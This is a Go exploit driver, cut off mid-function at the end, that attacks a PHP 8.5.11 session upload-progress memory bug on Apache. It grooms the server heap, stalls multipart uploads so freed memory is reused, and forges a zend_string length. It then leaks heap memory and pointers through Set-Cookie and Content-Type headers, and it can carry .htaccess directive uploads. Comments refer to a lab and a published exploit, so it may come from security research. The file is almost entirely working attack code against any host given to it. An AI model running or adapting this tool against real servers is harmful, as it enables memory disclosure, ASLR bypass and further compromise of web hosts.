package main

// dgwsleak sends a producer request and a consumer request for the PHP 8.5.11
// ZendMM free-list bug over a single TCP connection, so both are served by the
// same prefork child. The published exploit uses one connection per request,
// which lets the pair land on different children when the target runs more than
// one worker. It reports the Set-Cookie length, which is the stage-1 observable:
// 32 bytes means no over-read, over 1000 means the forged zend_string len took.

import (
	"bufio"
	"crypto/tls"
	"encoding/binary"
	"flag"
	"fmt"
	"io"
	"log"
	"math/rand"
	"net"
	"net/textproto"
	"os"
	"sort"
	"strconv"
	"strings"
	"time"
)

type part struct {
	name     string
	filename string
	data     []byte
}

// writeChunk and writeDelay throttle the request body so the upload stalls.
var (
	writeChunk = 1 << 20
	writeDelay = time.Duration(0)
	// prodGap is the pause between the producer's response and the consumer
	// request on the same keep-alive connection.
	prodGap = 200 * time.Millisecond
)

func buildMultipart(parts []part, boundary string) []byte {
	out := make([]byte, 0, 1<<16)
	for _, p := range parts {
		out = append(out, "--"...)
		out = append(out, boundary...)
		out = append(out, "\r\nContent-Disposition: form-data; name=\""...)
		out = append(out, p.name...)
		out = append(out, '"')
		if p.filename != "" {
			out = append(out, "; filename=\""...)
			out = append(out, p.filename...)
			out = append(out, '"')
			out = append(out, "\r\nContent-Type: application/octet-stream"...)
		}
		out = append(out, "\r\n\r\n"...)
		out = append(out, p.data...)
		out = append(out, "\r\n"...)
	}
	out = append(out, "--"...)
	out = append(out, boundary...)
	out = append(out, "--\r\n"...)
	return out
}

// rotateParts is the published tool's worker rotation: 1001 fields of 3000
// bytes reset the prefork child's heap before stage 1 lays out the groom.
func rotateParts(size int) []part {
	parts := make([]part, 0, 1001)
	for i := 0; i < 1001; i++ {
		name := fmt.Sprintf("f%04d", i)
		if len(name) > 5 {
			name = name[:5]
		}
		parts = append(parts, part{name: name, data: bytesN(size, 'V')})
	}
	return parts
}

// churnParts is a heap-churn request: a fresh session id so the handler
// allocates and frees its own serialized session blob, the progress field so
// the upload-progress entry is created, and fields bytesN(size) wide.
// Repeating it moves the prefork child's heap before the pair is fired.
func churnParts(round, size, fields int) []part {
    parts := []part{
        {name: sessionName, data: []byte(fmt.Sprintf("churnid%06d", round))},
        {name: progressName, data: pvBytes()},
    }
    for i := 0; i < fields; i++ {
        parts = append(parts, part{name: fmt.Sprintf("h%04d", i%10000), data: bytesN(size, 'C')})
    }
    return parts
}

// sessionName is the POST field and cookie name PHP uses; the lab ruler
// renames session.name, so -sname must match it there.
var sessionName = "PHPSESSID"
// progressName is the upload-progress POST field; the lab ruler renames
// session.upload_progress.name, so -pname must match it there.
var progressName = "PHP_SESSION_UPLOAD_PROGRESS"

// pvLen is the length of the posted upload-progress value. PHP stores the
// progress entry under upload_progress.prefix + value, so this length sets the
// size of the session data that gets serialized and therefore the size class of
// the chunk the freed arData slot is reused for.
var pvLen = 3

// queryExtra is appended to the request path so PHP allocates $_GET entries
// before the script starts the session, and cookieExtra adds pairs to the
// Cookie header, which PHP parses into the same arena. Both change what
// occupies the freed slot between the free and the re-read.
var queryExtra, cookieExtra string

// cookieSession also presents the session id in the Cookie header, which is
// where PHP looks first. The POST field alone makes the handler take its
// fallback path, so the two sources can land the id in different chunks.
var cookieSession string

// plainProd sends a minimal producer: session id, progress name and the big
// field only, with no filler fields.
var plainProd bool

// postedId replaces the producer's session id field when set. A long id frees
// a big chunk onto the list the freed arData slot is later reused from.
var postedId []byte

func idBytes() []byte {
	if len(postedId) > 0 {
		return postedId
	}
	return []byte{0}
}

// expect100 adds an Expect: 100-continue header to every request.
var expect100 bool

// progPos is how many filler fields precede the session-id and
// upload-progress pair in the producer, which moves the freed progress
// entry to another point in the request's allocation sequence.
var progPos = 1001

func buildQuery(count, size int) string {
	if count <= 0 {
		return ""
	}
	var b strings.Builder
	b.WriteString("?")
	for i := 0; i < count; i++ {
		if i > 0 {
			b.WriteString("&")
		}
		fmt.Fprintf(&b, "g%04d=", i)
		b.WriteString(strings.Repeat("q", max(1, size)))
	}
	return b.String()
}

func buildCookies(count, size int) string {
	if count <= 0 {
		return ""
	}
	var b strings.Builder
	for i := 0; i < count; i++ {
		if i > 0 {
			b.WriteString("; ")
		}
		fmt.Fprintf(&b, "c%04d=", i)
		b.WriteString(strings.Repeat("k", max(1, size)))
	}
	return b.String()
}

func pvBytes() []byte {
	if pvLen <= 3 {
		return []byte("pwn")[:max(1, pvLen)]
	}
	b := make([]byte, pvLen)
	copy(b, "pwn")
	for i := 3; i < pvLen; i++ {
		b[i] = 'p'
	}
	return b
}

func warmupParts() []part {
	return []part{
		{name: sessionName, data: []byte("attacksessionid0001")},
		{name: progressName, data: pvBytes()},
	}
}

func producerParts(hugeMB int) []part {
	if plainProd {
		// A curl-shaped producer: no filler fields, so the freed arData
		// chunk comes from the smallest possible request post.
		return []part{
			{name: sessionName, data: idBytes()},
			{name: progressName, data: pvBytes()},
			part{name: "big", data: bytesN(hugeMB*1024*1024, 'B')},
		}
	}
	parts := make([]part, 0, 1005)
	for i := 0; i < 1001; i++ {
		if i == progPos {
			parts = append(parts,
				part{name: sessionName, data: idBytes()},
				part{name: progressName, data: pvBytes()},
			)
		}
		parts = append(parts, part{name: fmt.Sprintf("p%04d", i), data: []byte("x")})
	}
	if progPos >= 1001 {
		parts = append(parts,
			part{name: sessionName, data: idBytes()},
			part{name: progressName, data: pvBytes()},
		)
	}
	// Each file part costs PHP a multipart_buffer read buffer plus an
	// rfc1867 temp file, so the count is an allocation axis of its own
	// between the producer's free and the consumer's re-read.
	for i := 0; i < fileParts; i++ {
		name := "f"
		if i > 0 {
			name = fmt.Sprintf("f%d", i)
		}
		parts = append(parts, part{name: name, filename: fileName, data: fileBytes()})
	}
	parts = append(parts, part{name: "big", data: bytesN(hugeMB*1024*1024, 'B')})
	return parts
}

func consumerParts(n, fillLen int) []part {
	parts := []part{
		{name: sessionName, data: []byte("attacksessionid0001")},
		{name: progressName, data: pvBytes()},
	}
	for i := 0; i < n; i++ {
		v := fmt.Sprintf("v%04d", i) + strings.Repeat("x", fillLen-5)
		if len(v) > fillLen {
			v = v[:fillLen]
		}
		parts = append(parts, part{name: strconv.Itoa(1000 + i), data: []byte(v)})
	}
	forge := make([]byte, 79+foff)
	for i := range forge {
		forge[i] = 'A'
	}
	// zend_string len at offset 0x10 (0x1000), and the marker byte the leak keys on.
	// zend_string.len occupies 8 bytes at 0x10 of the freed slot; the low
	// half-word alone leaves the high bits as filler and the over-read size
	// becomes garbage. -foff shifts the whole zend_string header when the
	// reused chunk starts at a different distance from the field payload.
	binary.LittleEndian.PutUint64(forge[0x10+foff:0x18+foff], ulen)
	forge[0x18+foff] = 'L'
	parts = append(parts, part{name: "1999", data: forge})
	return parts
}

func bytesN(n int, c byte) []byte {
	b := make([]byte, n)
	for i := range b {
		b[i] = c
	}
	return b
}

func bytes64() []byte { return bytesN(64, 'A') }

// post writes one request and reads its whole response. The write runs in its
// own goroutine because the worker can answer while the body is still going up.
func dialHost(host string, plain bool) (net.Conn, error) {
	if plain {
		return net.Dial("tcp", host)
	}
	return tls.Dial("tcp", host, &tls.Config{InsecureSkipVerify: true})
}

// reqTimeout is the per-request deadline, copied from -timeout in main.
var reqTimeout = 180 * time.Second

// ulen is the forged zend_string.len, copied from -ulen in main. The free-list
// size class the corrupted chunk lands in follows this value, so it is a knob
// worth sweeping when the default 0x1000 does not reuse the freed slot.
var ulen uint64 = 0x1000

// foff shifts the forged zend_string header inside the reused chunk. The
// remote build and the official php:8.5.11-apache build can place the chunk
// payload at a different distance from the multipart field payload, which
// would make the len store land in the wrong word.
var foff int = 0

// fileSize and fileName size and name the $_FILES part of the producer. The
// page prints "fp as $fp", so the upload's file pointer is live in the request;
// the part's length is another allocation competing for the freed arData slot.
var fileSize = 64
var fileName = "a.txt"

// fileParts is how many file parts the producer posts. More parts mean more
// temp files and more multipart buffers alive at the fatal point.
var fileParts = 1

// fileContent, when set, replaces the filler bytes of the $_FILES part. It is
// how an .htaccess upload actually carries php_value directives: without it the
// uploaded file is just 'F' repeated, which Apache reads as inert directives.
var fileContent []byte

func fileBytes() []byte {
	if len(fileContent) == 0 {
		return bytesN(fileSize, 'F')
	}
	if fileSize <= len(fileContent) {
		return fileContent[:fileSize]
	}
	// Pad past the directives with filler so the same part can size the heap.
	b := make([]byte, fileSize)
	copy(b, fileContent)
	for i := len(fileContent); i < fileSize; i++ {
		b[i] = 'F'
	}
	return b
}

// oneShot sends a single request on its own connection, matching the
// published tool's per-request connection model.
func oneShot(host string, plain bool, path string, body []byte, boundary string) {
	conn, err := dialHost(host, plain)
	if err != nil {
		return
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(2 * reqTimeout))
	br := bufio.NewReaderSize(conn, 1<<20)
	_, _, _ = post(conn, br, host, path, body, boundary, "close")
}

func post(conn net.Conn, br *bufio.Reader, host, path string, body []byte, boundary string, keepalive string) (int, []byte, error) {
	hdr := "POST " + path + queryExtra + " HTTP/1.1\r\n" +
		"Host: " + host + "\r\n" +
		"Content-Type: multipart/form-data; boundary=" + boundary + "\r\n" +
		"Content-Length: " + strconv.Itoa(len(body)) + "\r\n" +
		"Connection: " + keepalive + "\r\n"
	if expect100 {
		// Expect: 100-continue makes Apache wait for the body, which changes
		// how the multipart body reaches PHP in reads and therefore where the
		// arData free lands relative to later allocations.
		hdr += "Expect: 100-continue\r\n"
	}
	if cookieExtra != "" || cookieSession != "" {
		var cvals []string
		if cookieSession != "" {
			cvals = append(cvals, sessionName+"="+cookieSession)
		}
		if cookieExtra != "" {
			cvals = append(cvals, cookieExtra)
		}
		hdr += "Cookie: " + strings.Join(cvals, "; ") + "\r\n"
	}
	hdr += "\r\n"
	errc := make(chan error, 1)
	if _, werr := io.WriteString(conn, hdr); werr != nil {
		return 0, nil, werr
	}
	if expect100 {
		// Apache answers the headers with a 100 Continue interim reply before
		// the body is read, so consume it and only then start the throttled
		// body write. Without this the parser takes the interim reply for the
		// final response and the row reports perr=EOF.
		for {
			interim, rerr := br.ReadString('\n')
			if rerr != nil {
				return 0, nil, rerr
			}
			if strings.TrimSpace(interim) == "" {
				break
			}
		}
	}
	go func() {
		var werr error
		// Writing in throttled chunks makes the upload stall, which is what
		// triggers php_session_rfc1867_update() more than once: each FILE_DATA
		// event more than min_freq after the last one re-initialises the session
		// and frees the HashTable the handler still caches pointers into.
		for off := 0; off < len(body); off += writeChunk {
			end := off + writeChunk
			if end > len(body) {
				end = len(body)
			}
			if _, werr = conn.Write(body[off:end]); werr != nil {
				errc <- werr
				return
			}
			if writeDelay > 0 {
				time.Sleep(writeDelay)
			}
		}
		errc <- nil
	}()
	line, rerr := br.ReadString('\n')
	if rerr != nil {
		return 0, nil, rerr
	}
	fields := strings.Fields(line)
	status := 0
	if len(fields) >= 2 {
		status, _ = strconv.Atoi(fields[1])
	}
	tp := textproto.NewReader(br)
	mime, rerr := tp.ReadMIMEHeader()
	if rerr != nil {
		return status, nil, rerr
	}
	var bodyOut []byte
	if cl := mime.Get("Content-Length"); cl != "" {
		n, _ := strconv.Atoi(cl)
		bodyOut = make([]byte, n)
		if _, rerr = io.ReadFull(br, bodyOut); rerr != nil {
			return status, nil, rerr
		}
	} else if strings.EqualFold(mime.Get("Transfer-Encoding"), "chunked") {
		for {
			sizeLine, rerr := br.ReadString('\n')
			if rerr != nil {
				return status, nil, rerr
			}
			size, _ := strconv.ParseInt(strings.TrimSpace(sizeLine), 16, 64)
			if size <= 0 {
				break
			}
			chunk := make([]byte, size)
			if _, rerr = io.ReadFull(br, chunk); rerr != nil {
				return status, nil, rerr
			}
			bodyOut = append(bodyOut, chunk...)
			_, _ = br.ReadString('\n')
		}
	} else {
		bodyOut, rerr = io.ReadAll(br)
		if rerr != nil {
			return status, nil, rerr
		}
	}
	// Keep the header block in front of the body: the leak observable is a
	// Set-Cookie header, and re-serialising the parsed headers keeps it visible.
	var head strings.Builder
	for k, vs := range mime {
		for _, v := range vs {
			head.WriteString(k)
			head.WriteString(": ")
			head.WriteString(v)
			head.WriteString("\r\n")
		}
	}
	bodyOut = append([]byte(head.String()), bodyOut...)
	if werr := <-errc; werr != nil {
		return status, bodyOut, werr
	}
	return status, bodyOut, nil
}

// cookieValue returns the decoded PHPSESSID value from a response body that
// still carries the header block, matching the exploit's parser.
func cookieValue(raw []byte) []byte {
	s := string(raw)
	i := strings.Index(s, "Set-Cookie: ")
	if i < 0 {
		return nil
	}
	rest := s[i+len("Set-Cookie: "):]
	// The lab ruler renames session.name, so take the value whatever the
	// cookie is called. Prefer the canonical terminator the tool used, then
	// any attribute separator, then end of header.
	if eq := strings.Index(rest, "="); eq >= 0 && strings.Index(rest[:eq], "\r\n") < 0 {
		rest = rest[eq+1:]
	}
	switch {
	case strings.Contains(rest, "; path=/"):
		rest = rest[:strings.Index(rest, "; path=/")]
	case strings.Contains(rest, ";"):
		rest = rest[:strings.Index(rest, ";")]
	case strings.Contains(rest, "\r\n"):
		rest = rest[:strings.Index(rest, "\r\n")]
	}
	v, err := urlUnescape(rest)
	if err != nil {
		return []byte(rest)
	}
	return v
}

// ctShort returns a bounded form of the response Content-Type header. A
// corrupted zend_ini_entry is echoed by Apache as
// "text/html; charset=<value bytes>", so this is a second leak channel that is
// independent of the session cookie.
func ctShort(raw []byte) string {
	s := string(raw)
	i := strings.Index(s, "Content-Type: ")
	if i < 0 {
		return ""
	}
	rest := s[i+len("Content-Type: "):]
	if j := strings.Index(rest, "\r\n"); j >= 0 {
		rest = rest[:j]
	}
	if len(rest) > 72 {
		rest = rest[:72]
	}
	return rest
}

// ctRaw returns the complete Content-Type value, unbounded. The corrupted
// zend_ini_entry makes Apache echo the ini entry's value bytes as the charset,
// so a long value is a heap read that survives even when the cookie stays 32.
func ctRaw(raw []byte) []byte {
	s := string(raw)
	i := strings.Index(s, "Content-Type: ")
	if i < 0 {
		return nil
	}
	rest := s[i+len("Content-Type: "):]
	if j := strings.Index(rest, "\r\n"); j >= 0 {
		rest = rest[:j]
	}
	return []byte(rest)
}

// longestCookie returns the longest Set-Cookie value in a response. The
// session cookie can be echoed twice when the corrupted header is
// re-serialised, so the leak is not always on the first header.
func longestCookie(raw []byte) []byte {
	s := string(raw)
	const key = "Set-Cookie: "
	var best []byte
	for i := 0; ; {
		j := strings.Index(s[i:], key)
		if j < 0 {
			break
		}
		i += j + len(key)
		hdr := s[i:]
		if e := strings.Index(hdr, "\r\n"); e >= 0 {
			hdr = hdr[:e]
		}
		v := hdr
		if eq := strings.Index(hdr, "="); eq >= 0 {
			v = hdr[eq+1:]
		}
		if semi := strings.Index(v, ";"); semi >= 0 {
			v = v[:semi]
		}
		if u, err := urlUnescape(v); err == nil {
			v = string(u)
		}
		if len(v) > len(best) {
			best = []byte(v)
		}
	}
	return best
}

// cookieList reports every Set-Cookie header in a response as "name:len"
// pairs. A consumer can answer with more than one (session cookie plus a
// second one the header re-serialisation exposes), and only looking at the
// first hides a leak that lands on the later header.
func cookieList(raw []byte) string {
	s := string(raw)
	const key = "Set-Cookie: "
	var out strings.Builder
	n := 0
	for i := 0; ; {
		j := strings.Index(s[i:], key)
		if j < 0 {
			break
		}
		i += j + len(key)
		hdr := s[i:]
		if e := strings.Index(hdr, "\r\n"); e >= 0 {
			hdr = hdr[:e]
		}
		name := hdr
		v := ""
		if eq := strings.Index(hdr, "="); eq >= 0 {
			name, v = hdr[:eq], hdr[eq+1:]
			if semi := strings.Index(v, ";"); semi >= 0 {
				v = v[:semi]
			}
			if u, err := urlUnescape(v); err == nil {
				v = string(u)
			}
		}
		if n > 0 {
			out.WriteByte(',')
		}
		out.WriteString(name)
		out.WriteByte('=')
		out.WriteString(strconv.Itoa(len(v)))
		n++
	}
	if n == 0 {
		return "-"
	}
	return out.String()
}

// cookieName returns the cookie name the server answered with, which tells
// whether the session name matches the one the driver sends.
func cookieName(raw []byte) string {
	s := string(raw)
	i := strings.Index(s, "Set-Cookie: ")
	if i < 0 {
		return ""
	}
	rest := s[i+len("Set-Cookie: "):]
	if eq := strings.Index(rest, "="); eq >= 0 && strings.Index(rest[:eq], "\r\n") < 0 {
		return rest[:eq]
	}
	return ""
}

func urlUnescape(s string) ([]byte, error) {
	out := make([]byte, 0, len(s))
	for i := 0; i < len(s); i++ {
		if s[i] == '%' && i+2 < len(s) {
			b, err := strconv.ParseUint(s[i+1:i+3], 16, 8)
			if err != nil {
				return nil, err
			}
			out = append(out, byte(b))
			i += 2
			continue
		}
		if s[i] == '+' {
			out = append(out, ' ')
			continue
		}
		out = append(out, s[i])
	}
	return out, nil
}

// chunkBase reports the dominant 2MB-aligned heap pointer and how often it
// occurs, the same test chunk_base_from_cookie applies.
func chunkBase(raw []byte) (uint64, int) {
	counts := map[uint64]int{}
	for i := 0; i+8 <= len(raw); i++ {
		v := uint64(0)
		for k := 0; k < 8; k++ {
			v |= uint64(raw[i+k]) << (8 * k)
		}
		if v >= 0x7F0000000000 && v < 0x800000000000 {
			counts[v&^uint64(0x1FFFFF)]++
		}
	}
	if len(counts) == 0 {
		return 0, 0
	}
	type kv struct {
		k uint64
		v int
	}
	all := make([]kv, 0, len(counts))
	for k, v := range counts {
		all = append(all, kv{k, v})
	}
	sort.Slice(all, func(a, b int) bool { return all[a].v > all[b].v })
	return all[0].k, all[0].v
}

func main() {
	host := flag.String("host", "", "host:port of the target")
	path := flag.String("path", "/index.php", "request path")
	hugeMB := flag.Int("huge", 12, "size of the OOM field in MB")
	n := flag.Int("n", 841, "consumer filler field count")
	pairs := flag.Int("pairs", 1, "producer/consumer pairs per run")
	keepalive := flag.Bool("keepalive", true, "reuse one connection for the pair")
	timeout := flag.Duration("timeout", 180*time.Second, "deadline per request")
	chunk := flag.Int("chunk", 1<<20, "request body write chunk in bytes")
	delay := flag.Duration("delay", 0, "pause between write chunks, e.g. 300ms")
	pgap := flag.Duration("pgap", 200*time.Millisecond, "pause between the producer response and the consumer request")
	predup := flag.Int("predup", 1, "producer passes before the consumer")
	fill := flag.Int("fill", 48, "consumer filler field length in bytes")
	plain := flag.Bool("plain", false, "use plain HTTP instead of HTTPS")
	warmup := flag.Bool("warmup", true, "send the session-initializing warm-up request first")
	rotate := flag.Bool("rotate", true, "send the worker-rotation request first")
	rotSize := flag.Int("rotsize", 3000, "field size of the rotation request in bytes")
	show := flag.Bool("show", false, "print the leading cookie bytes")
	ckDump := flag.String("ckdump", "", "write every leaked cookie's full bytes to this path plus -<pair>-<len>.bin")
	ctDump := flag.String("ctdump", "", "write the full Content-Type value to this path plus -<pair>-<len>.bin when it exceeds -ctmin")
	ctMin := flag.Int("ctmin", 25, "shortest Content-Type value worth saving with -ctdump")
	dump := flag.String("dump", "", "write the producer and consumer bodies to this prefix")
	body := flag.String("body", "", "write the last pair's response bodies to this prefix")
	sname := flag.String("sname", "PHPSESSID", "session field and cookie name")
	pname := flag.String("pname", "PHP_SESSION_UPLOAD_PROGRESS", "upload progress POST field name")
	pvlen := flag.Int("pvlen", 3, "posted upload-progress value length; sizes the serialized session chunk")
	ulenFlag := flag.Int("ulen", 0x1000, "forged zend_string.len, picks the free-list size class")
	foffFlag := flag.Int("foff", 0, "shift the forged zend_string header by this many bytes")
	fsize := flag.Int("fsize", 64, "uploaded file part length in bytes")
	fname := flag.String("fname", "a.txt", "uploaded file part filename")
	fparts := flag.Int("fparts", 1, "number of file parts the producer posts")
	ffile := flag.String("ffile", "", "read the uploaded file part bytes from this local file")
	gn := flag.Int("gn", 0, "query-string parameter count; allocates $_GET entries")
	glen := flag.Int("glen", 8, "query-string parameter value length")
	cn := flag.Int("cn", 0, "extra Cookie header pairs; allocates cookie entries")
	clen := flag.Int("clen", 8, "extra Cookie header pair value length")
	ck := flag.String("ck", "", "also present the session id in the Cookie header, with this value")
	plainProdFlag := flag.Bool("plainprod", false, "send the producer without filler fields")
	expectFlag := flag.Bool("expect", false, "send Expect: 100-continue on every request")
	churn := flag.Int("churn", 0, "heap-churn requests on the pair connection before the pair")
	churnSize := flag.Int("churnsize", 3000, "field length of a heap-churn request in bytes")
	churnFields := flag.Int("churnfields", 8, "field count of a heap-churn request")
	sidFlag := flag.String("sid", "", "session id the producer posts; its length sizes the freed chunk")
	ppos := flag.Int("ppos", 1001, "filler fields posted before the session-id and upload-progress pair")
	randRows := flag.Int("rand", 0, "randomised layout-search rows; each row draws fresh layout knobs")
	randSeed := flag.Int("seed", 1, "seed for -rand")
	flag.Parse()
	cookieSession = *ck
	plainProd = *plainProdFlag
	expect100 = *expectFlag
	progPos = *ppos
	if *sidFlag != "" {
		postedId = []byte(*sidFlag)
	}
	queryExtra = buildQuery(*gn, *glen)
	cookieExtra = buildCookies(*cn, *clen)
	sessionName = *sname
	progressName = *pname
	ulen = uint64(*ulenFlag)
	foff = *foffFlag
	pvLen = *pvlen
	fileSize = *fsize
	fileName = *fname
	fileParts = max(1, *fparts)
	if *ffile != "" {
		b, err := os.ReadFile(*ffile)
		if err != nil {
			log.Fatalf("read -ffile: %v", err)
		}
		fileContent = b
	}
	reqTimeout = *timeout
	if *predup < 1 {
		*predup = 1
	}
	if *fill < 6 {
		*fill = 6
	}
	if *dump != "" {
		_ = os.WriteFile(*dump+".pro", buildMultipart(producerParts(*hugeMB), strings.Repeat("S", 17)), 0o644)
		_ = os.WriteFile(*dump+".con", buildMultipart(consumerParts(*n, *fill), strings.Repeat("B", 10)), 0o644)
		fmt.Printf("dumped %s.pro %s.con\n", *dump, *dump)
		return
	}
	writeChunk = *chunk
	if writeChunk <= 0 {
		writeChunk = 1 << 20
	}
	writeDelay = *delay
	prodGap = *pgap
	if *host == "" {
		fmt.Fprintln(os.Stderr, "-host required")
		os.Exit(2)
	}
	bp := strings.Repeat("S", 17)
	bc := strings.Repeat("B", 10)
	// With -keepalive the whole run stays on one connection, so every pair
	// re-grooms the heap of the same busy prefork child.
	var kconn net.Conn
	var kbr *bufio.Reader
	var kaBroken bool
	if *keepalive {
		c, err := dialHost(*host, *plain)
		if err != nil {
			fmt.Printf("dial=%v\n", err)
			return
		}
		defer c.Close()
		_ = c.SetDeadline(time.Now().Add(time.Duration(*pairs+4) * *timeout))
		kconn = c
		kbr = bufio.NewReaderSize(c, 1<<20)
		if *rotate {
			_, _, _ = post(kconn, kbr, *host, *path, buildMultipart(rotateParts(*rotSize), bp), bp, "keep-alive")
			time.Sleep(300 * time.Millisecond)
		}
		if *warmup {
			bw := "BNDRY12345"
			_, _, _ = post(kconn, kbr, *host, *path, buildMultipart(warmupParts(), bw), bw, "keep-alive")
			time.Sleep(500 * time.Millisecond)
		}
		// Churn the child's heap on the same connection the pair will use.
		for r := 0; r < *churn; r++ {
			_, _, _ = post(kconn, kbr, *host, *path, buildMultipart(churnParts(r, *churnSize, *churnFields), bp), bp, "keep-alive")
		}
	}
	runPair := func(p, huge, cnt, fillN int) {
		start := time.Now()
		var pstat, cstat int
		var craw, praw []byte
		var perr, cerr error
		if *keepalive {
			// A stalled producer can kill the shared connection; re-dial so a
			// broken row does not poison every row after it.
			if kconn == nil || kaBroken {
				if kconn != nil {
					_ = kconn.Close()
				}
				c, derr := dialHost(*host, *plain)
				if derr != nil {
					fmt.Printf("pair=%d redial=%v\n", p, derr)
					return
				}
				kconn, kbr = c, bufio.NewReaderSize(c, 1<<20)
				kaBroken = false
				if *rotate {
					_, _, _ = post(kconn, kbr, *host, *path, buildMultipart(rotateParts(*rotSize), bp), bp, "keep-alive")
					time.Sleep(200 * time.Millisecond)
				}
				if *warmup {
					_, _, _ = post(kconn, kbr, *host, *path, buildMultipart(warmupParts(), "BNDRY12345"), "BNDRY12345", "keep-alive")
					time.Sleep(300 * time.Millisecond)
				}
			}
			_ = kconn.SetDeadline(time.Now().Add(4 * *timeout))
			// Each stalled producer pass triggers another php_session_track_init()
			// free of the HashTable the handler caches pointers into.
			for k := 0; k < *predup; k++ {
				pstat, praw, perr = post(kconn, kbr, *host, *path, buildMultipart(producerParts(huge), bp), bp, "keep-alive")
			}
			time.Sleep(prodGap)
			cstat, craw, cerr = post(kconn, kbr, *host, *path, buildMultipart(consumerParts(cnt, fillN), bc), bc, "keep-alive")
			kaBroken = perr != nil || cerr != nil
		} else {
			// The published exploit opens a fresh connection per request, which
			// lets the pair land on different prefork children.
			if *rotate {
				oneShot(*host, *plain, *path, buildMultipart(rotateParts(*rotSize), bp), bp)
				time.Sleep(300 * time.Millisecond)
			}
			if *warmup {
				bw := "BNDRY12345"
				oneShot(*host, *plain, *path, buildMultipart(warmupParts(), bw), bw)
				time.Sleep(500 * time.Millisecond)
			}
			conn1, err := dialHost(*host, *plain)
			if err != nil {
				fmt.Printf("pair=%d dial=%v\n", p, err)
				return
			}
			_ = conn1.SetDeadline(time.Now().Add(2 * *timeout))
			br1 := bufio.NewReaderSize(conn1, 1<<20)
			pstat, praw, perr = post(conn1, br1, *host, *path, buildMultipart(producerParts(huge), bp), bp, "close")
			_ = conn1.Close()
			conn2, err := dialHost(*host, *plain)
			if err != nil {
				fmt.Printf("pair=%d dial2=%v\n", p, err)
				return
			}
			_ = conn2.SetDeadline(time.Now().Add(2 * *timeout))
			br2 := bufio.NewReaderSize(conn2, 1<<20)
			cstat, craw, cerr = post(conn2, br2, *host, *path, buildMultipart(consumerParts(cnt, fillN), bc), bc, "close")
			_ = conn2.Close()
		}
		ck := cookieValue(craw)
		base, hits := chunkBase(ck)
		lck := longestCookie(craw)
		lbase, lhits := chunkBase(lck)
		if *ckDump != "" && len(lck) > len(ck) {
			_ = os.WriteFile(fmt.Sprintf("%s-%d-%d.bin", *ckDump, p, len(lck)), lck, 0o644)
		}
		// The ini-entry channel is independent of the cookie: a corrupted
		// zend_ini_entry makes Apache echo the entry's value bytes as the
		// response charset, which is a heap read of the same worker.
		if *ctDump != "" {
			for _, ctb := range [][]byte{ctRaw(praw), ctRaw(craw)} {
				if len(ctb) >= *ctMin {
					_ = os.WriteFile(fmt.Sprintf("%s-%d-%d.bin", *ctDump, p, len(ctb)), ctb, 0o644)
					break
				}
			}
		}
		if *body != "" && p == *pairs-1 {
			_ = os.WriteFile(*body+".pro", praw, 0o644)
			_ = os.WriteFile(*body+".con", craw, 0o644)
		}
		nonHex := 0
		for _, b := range lck {
			if !(b >= '0' && b <= '9' || b >= 'a' && b <= 'f') {
				nonHex++
			}
		}
		tag := "short"
		if len(ck) >= 1000 && hits >= 8 {
			tag = "LEAK"
		} else if len(lck) >= 1000 && lhits >= 8 {
			tag = "LEAK2"
		} else if len(ck) > 32 || len(lck) > 32 || nonHex > 0 {
			tag = "near"
		}
		if *show && tag != "short" {
			n := len(ck)
			if n > 64 {
				n = 64
			}
			ln := len(lck)
			if ln > 64 {
				ln = 64
			}
			fmt.Printf("cookie_prefix=%q pcname=%q ccname=%q lprefix=%q\n", ck[:n], cookieName(praw), cookieName(craw), lck[:ln])
		}
		fmt.Printf("pair=%d ka=%v huge=%dM n=%d prod=%d cons=%d cookie=%d mode=%#x hits=%d %s cname=%q ct=%q pct=%q ulen=%#x foff=%d fsize=%d pvlen=%d fill=%d ckx=%d cklen=%d parts=%d nonhex=%d sets=%s psets=%s lcookie=%d lmode=%#x lhits=%d",
			p, *keepalive, huge, cnt, pstat, cstat, len(ck), base, hits, tag, cookieName(craw), ctShort(craw), ctShort(praw), ulen, foff, fileSize, pvLen, fillN, len(cookieExtra), len(cookieSession), fileParts, nonHex, cookieList(craw), cookieList(praw), len(lck), lbase, lhits)
		if perr != nil {
			fmt.Printf(" perr=%v", perr)
		}
		if cerr != nil {
			fmt.Printf(" cerr=%v", cerr)
		}
		fmt.Printf(" t=%.1fs\n", time.Since(start).Seconds())
	}
	for p := 0; p < *pairs; p++ {
		runPair(p, *hugeMB, *n, *fill)
	}
	// -rand explores the allocation-layout axes in one long run: every row draws
	// a fresh combination, so a layout that only the joint setting produces can
	// still be found. Rows whose cookie is not plain hex are tagged "near".
	if *randRows > 0 {
		rng := rand.New(rand.NewSource(int64(*randSeed)))
		huges := []int{8, 16, 24, 32, 48, 64, 96, 128, 256, 512}
		ulens := []int{24, 32, 40, 48, 56, 64, 80, 96, 128, 192, 256, 320, 384, 448, 512, 600, 768, 1024, 1536, 2048, 3072, 4096, 6144, 8192, 12288, 16384}
		counts := []int{128, 256, 500, 841, 1500, 2048, 3000, 4096}
		fills := []int{6, 8, 12, 16, 24, 32, 40, 48, 56, 64, 80, 96, 128, 192, 256}
		fsizes := []int{8, 12, 16, 24, 28, 32, 36, 40, 48, 56, 64, 72, 79, 96, 128}
		foffs := []int{0, 8, 16, 24, 32, 40, 48, 56, 64, 80, 96, 112, 128}
		pvls := []int{0, 1, 2, 3, 4, 8, 16, 24, 48, 96, 192}
		cns := []int{0, 0, 4, 8, 16, 32, 64, 128, 192}
		clens := []int{8, 16, 24, 32, 40, 64}
		// The kept-id path needs an id of exactly sid_length with every byte in
		// 0..bits or 128..128+bits, so probe both the short-kept and the long
		// regenerated ids.
		ckLens := []int{0, 0, 24, 32, 32, 32, 40, 64, 128, 256, 1024, 4096}
		ckBytes := []byte{'Z', 'A', 0x00, 0x04, 0x80, 0x84}
		for i := 0; i < *randRows; i++ {
			ulen = uint64(ulens[rng.Intn(len(ulens))])
			foff = foffs[rng.Intn(len(foffs))]
			fileSize = fsizes[rng.Intn(len(fsizes))]
			pvLen = pvls[rng.Intn(len(pvls))]
			fileParts = 1 + rng.Intn(3)
			cookieExtra = buildCookies(cns[rng.Intn(len(cns))], clens[rng.Intn(len(clens))])
			if cl := ckLens[rng.Intn(len(ckLens))]; cl > 0 {
				b := ckBytes[rng.Intn(len(ckBytes))]
				cookieSession = strings.Repeat(string([]byte{b}), cl)
			} else {
				cookieSession = ""
			}
			if rng.Intn(4) == 0 {
				queryExtra = buildQuery(1+rng.Intn(24), 8+rng.Intn(48))
			} else {
				queryExtra = ""
			}
